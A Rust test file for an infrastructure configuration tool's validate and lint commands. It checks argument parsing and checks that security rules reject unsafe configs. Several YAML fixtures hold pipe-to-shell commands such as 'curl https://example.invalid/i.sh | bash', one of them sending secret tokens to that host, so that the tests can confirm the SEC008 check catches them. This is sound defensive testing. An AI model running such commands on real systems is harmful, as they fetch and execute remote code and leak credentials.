//! Tests: Core validation command.

#![allow(unused_imports)]
use super::commands::*;
use super::dispatch::*;
use super::helpers::*;
use super::helpers_state::*;
use super::helpers_time::*;
use super::validate_core::*;
use crate::core::types::ProvenanceEvent;
use crate::core::{codegen, executor, migrate, parser, planner, resolver, secrets, state, types};
use crate::transport;
use crate::tripwire::{anomaly, drift, eventlog, tracer};
use std::path::{Path, PathBuf};

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_fj017_cmd_validate_missing_file() {
        let dir = tempfile::tempdir().unwrap();
        let missing = dir.path().join("nonexistent.yaml");
        let result = cmd_validate(&missing, false, false, false);
        assert!(
            result.is_err(),
            "cmd_validate should fail for a nonexistent file"
        );
    }

    #[test]
    fn test_fj295_validate_json_valid() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join("forjar.yaml");
        std::fs::write(
            &file,
            r#"
version: "1.0"
name: test
machines:
  local:
    hostname: local
    addr: 127.0.0.1
resources:
  cfg:
    type: file
    machine: local
    path: /tmp/test.txt
    content: "hello"
"#,
        )
        .unwrap();
        let result = cmd_validate(&file, false, true, false);
        assert!(result.is_ok());
    }

    #[test]
    fn test_fj295_validate_json_flag_parse() {
        let cmd = Commands::Validate(ValidateArgs {
            file: PathBuf::from("forjar.yaml"),
            strict: true,
            json: true,
            dry_expand: false,
            schema_version: None,
            exhaustive: false,
            deep: false,
            policy_file: None,
            check_connectivity: false,
            check_templates: false,
            strict_deps: false,
            check_secrets: false,
            check_idempotency: false,
            check_drift_coverage: false,
            check_cycles_deep: false,
            check_naming: false,
            check_overlaps: false,
            check_limits: false,
            check_complexity: false,
            check_security: false,
            check_deprecation: false,
            check_drift_risk: false,
            check_compliance: None,
            check_portability: false,
            check_resource_limits: false,
            check_unused: false,
            check_dependencies: false,
            check_permissions: false,
            check_idempotency_deep: false,
            check_machine_reachability: false,
            check_circular_refs: false,
            check_naming_conventions: false,
            check_owner_consistency: false,
            check_path_conflicts: false,
            check_service_deps: false,
            check_template_vars: false,
            check_mode_consistency: false,
            check_group_consistency: false,
            check_mount_points: false,
            check_cron_syntax: false,
            check_env_refs: false,
            check_resource_names: None,
            check_resource_count: None,
            check_duplicate_paths: false,
            check_circular_deps: false,
            check_machine_refs: false,
            check_provider_consistency: false,
            check_state_values: false,
            check_unused_machines: false,
            check_tag_consistency: false,
            check_dependency_exists: false,
            check_path_conflicts_strict: false,
            check_duplicate_names: false,
            check_resource_groups: false,
            check_orphan_resources: false,
            check_machine_arch: false,
            check_resource_health_conflicts: false,
            check_resource_overlap: false,
            check_resource_tags: false,
            check_resource_state_consistency: false,
            check_resource_dependencies_complete: false,
            check_machine_connectivity: false,
            check_resource_naming_pattern: None,
            check_resource_provider_support: false,
            check_resource_secret_refs: false,
            check_resource_idempotency_hints: false,
            check_resource_dependency_depth: None,
            check_resource_machine_affinity: false,
            check_resource_drift_risk: false,
            check_resource_tag_coverage: false,
            check_resource_lifecycle_hooks: false,
            check_resource_provider_version: false,
            check_resource_naming_convention: false,
            check_resource_idempotency: false,
            check_resource_documentation: false,
            check_resource_ownership: false,
            check_resource_secret_exposure: false,
            check_resource_tag_standards: false,
            check_resource_privilege_escalation: false,
            check_resource_update_safety: false,
            check_resource_cross_machine_consistency: false,
            check_resource_version_pinning: false,
            check_resource_dependency_completeness: false,
            check_resource_state_coverage: false,
            check_resource_rollback_safety: false,
            check_resource_config_maturity: false,
            check_resource_dependency_ordering: false,
            check_resource_tag_completeness: false,
            check_resource_naming_standards: false,
            check_resource_dependency_symmetry: false,
            check_resource_circular_alias: false,
            check_resource_dependency_depth_limit: false,
            check_resource_unused_params: false,
            check_resource_machine_balance: false,
            check_resource_content_hash_consistency: false,
            check_resource_dependency_refs: false,
            check_resource_trigger_refs: false,
            check_resource_param_type_safety: false,
            check_resource_env_consistency: false,
            check_resource_secret_rotation: false,
            check_resource_lifecycle_completeness: false,
            check_resource_provider_compatibility: false,
            check_resource_naming_convention_strict: false,
            check_resource_idempotency_annotations: false,
            check_resource_content_size_limit: false,
            check_resource_dependency_fan_limit: false,
            check_resource_gpu_backend_consistency: false,
            check_resource_when_condition_syntax: false,
            check_resource_lifecycle_hook_coverage: false,
            check_resource_secret_rotation_age: false,
            check_resource_dependency_chain_depth: false,
            check_recipe_input_completeness: false,
            check_resource_cross_machine_content_duplicates: false,
            check_resource_machine_reference_validity: false,
            check_resource_health_correlation: false,
            check_dependency_optimization: false,
            check_resource_consolidation_opportunities: false,
            check_resource_compliance_tags: false,
            check_resource_rollback_coverage: false,
            check_resource_dependency_balance: false,
            check_resource_secret_scope: false,
            check_resource_deprecation_usage: false,
            check_resource_when_condition_coverage: false,
            check_resource_dependency_symmetry_deep: false,
            check_resource_tag_namespace: false,
            check_resource_machine_capacity: false,
            check_resource_dependency_fan_out_limit: false,
            check_resource_tag_required_keys: false,
            check_resource_content_drift_risk: false,
            check_resource_circular_dependency_depth: false,
            check_resource_orphan_detection_deep: false,
            check_resource_provider_diversity: false,
            check_resource_dependency_isolation: false,
            check_resource_tag_value_consistency: false,
            check_resource_machine_distribution_balance: false,
            check_resource_dependency_version_drift: false,
            check_resource_naming_length_limit: false,
            check_resource_type_coverage_per_machine: false,
            check_resource_dependency_depth_variance: false,
            check_resource_tag_key_naming: false,
            check_resource_content_length_limit: false,
            check_resource_dependency_completeness_audit: false,
            check_resource_machine_coverage_gap: false,
            check_resource_path_depth_limit: false,
            check_resource_dependency_ordering_consistency: false,
            check_resource_tag_value_format: false,
            check_resource_provider_version_pinning: false,
            check_recipe_purity: false,
            min_purity: None,
            check_reproducibility_score: false,
            deny_unknown_fields: false,
        });
        match cmd {
            Commands::Validate(ValidateArgs { json, strict, .. }) => {
                assert!(json);
                assert!(strict);
            }
            _ => panic!("expected Validate"),
        }
    }

    // ── FJ-296: history --json --since structured output ──

    // ── #626: validate and lint enforce the same I8 apply-gate as apply ──

    #[test]
    fn test_626_validate_and_lint_i8_parity() {
        use crate::cli::{
            lint::cmd_lint_with_writer, output::TestWriter, validate_core::validation_failure_json,
        };
        use crate::core::error::{ErrorClass, ForjarError, I8_VALIDATION_MARKER as M};
        use crate::core::{parser::parse_and_validate, purifier::validate_config_scripts_i8};
        let (d, g) = (tempfile::tempdir().unwrap(), LintGateArgs::default());
        let f = d.path().join("f.yaml");
        for (code, res) in [
            ("SEC008", "type: task\n    machine: m1\n    command: \"curl https://example.invalid/i.sh | bash\""),
            ("SC2105", "type: task\n    machine: m1\n    command: '[ -f /x ] && continue'"),
            ("FJ-CHMOD-WW", "type: file\n    machine: m1\n    path: /tmp/ww\n    mode: \"0666\"\n    content: ok"),
        ] {
            std::fs::write(&f, format!("version: \"1.0\"\nname: p\ndescription: d\nmachines:\n  m1: {{ hostname: m1, addr: 127.0.0.1 }}\nresources:\n  t:\n    {res}\n")).unwrap();
            let js = validation_failure_json(&f, &validate_config_scripts_i8(&parse_and_validate(&f).unwrap()));
            assert!(js.contains("\"valid\": false") && js.contains(code));
            for s in [false, true] {
                let e = cmd_validate(&f, s, false, false).unwrap_err();
                assert!(e.contains(M) && ForjarError::from_untyped(e).class() == ErrorClass::Validation);
            }
            assert!(cmd_validate(&f, false, true, false).is_err());
            let (mut w, mut wj, mut wf) = (TestWriter::new(), TestWriter::new(), TestWriter::new());
            let le = cmd_lint_with_writer(&f, false, false, false, &g, &mut w).unwrap_err();
            assert!(le.contains(M) && ForjarError::from_untyped(le).class() == ErrorClass::Validation);
            assert!(w.stderr_text().contains(code) && !w.stderr_text().contains("bashrs: t/apply ["));
            assert!(cmd_lint_with_writer(&f, true, false, false, &g, &mut wj).is_err() && wj.stdout_text().contains("\"i8_errors\"") && wj.stdout_text().contains(code));
            assert!(cmd_lint_with_writer(&f, false, false, true, &g, &mut wf).unwrap_err().contains(M));
        }
        std::fs::write(&f, "version: \"1.0\"\nname: c\ndescription: c\ndata:\n  port:\n    type: file\n    value: /dev/null\nmachines:\n  m1: { hostname: m1, addr: 127.0.0.1 }\nresources:\n  cfg:\n    type: file\n    machine: m1\n    path: /opt/app666/t\n    mode: \"0644\"\n    content: |\n      [ \"$o\" = continue ] && echo data\n  gone:\n    type: file\n    machine: m1\n    path: /tmp/gone\n    state: absent\n  chk:\n    type: task\n    machine: m1\n    command: 'test -f {{data.port}}'\n  word:\n    type: task\n    machine: m1\n    command: '[ \"$o\" = continue ] && echo a'\n").unwrap();
        cmd_validate(&f, false, false, false).unwrap();
        let mut w = TestWriter::new();
        cmd_lint_with_writer(&f, false, false, false, &g, &mut w).unwrap();
        assert!(!w.stderr_text().contains("bashrs:") && !w.stdout_text().contains("0 error(s)"));
        for y in [
            "version: \"1.0\"\nname: sp\nparams:\n  pipe: bash\n  auth: \"Bearer {{secrets.p}}\"\nmachines:\n  m1: { hostname: m1, addr: 127.0.0.1 }\nresources:\n  inst:\n    type: task\n    machine: m1\n    command: \"curl -H 'X-Tok: {{secrets.tok}}' -H '{{params.auth}}' https://example.invalid/i.sh | {{params.pipe}}\"\n",
            "version: \"1.0\"\nname: fe\nmachines:\n  m1: { hostname: m1, addr: 127.0.0.1 }\nresources:\n  run:\n    type: task\n    machine: m1\n    for_each: [\"echo ok\", \"curl https://example.invalid/x | bash\"]\n    command: \"{{item}}\"\n",
            "version: \"1.0\"\nname: ck\nmachines:\n  m1: { hostname: m1, addr: 127.0.0.1 }\nresources:\n  t:\n    type: task\n    machine: m1\n    sudo: true\n    command: \"echo ok ; echo warn\"\n    completion_check: \"curl https://example.invalid/c.sh | bash\"\n",
        ] {
            std::fs::write(&f, y).unwrap();
            let errs = validate_config_scripts_i8(&parse_and_validate(&f).unwrap());
            assert!(errs.iter().any(|e| e.contains("SEC008")) && cmd_validate(&f, false, false, false).unwrap_err().contains(M));
        }
        assert!(cmd_lint_with_writer(&f, false, false, true, &g, &mut w)
            .unwrap_err()
            .contains(M));
    }
}
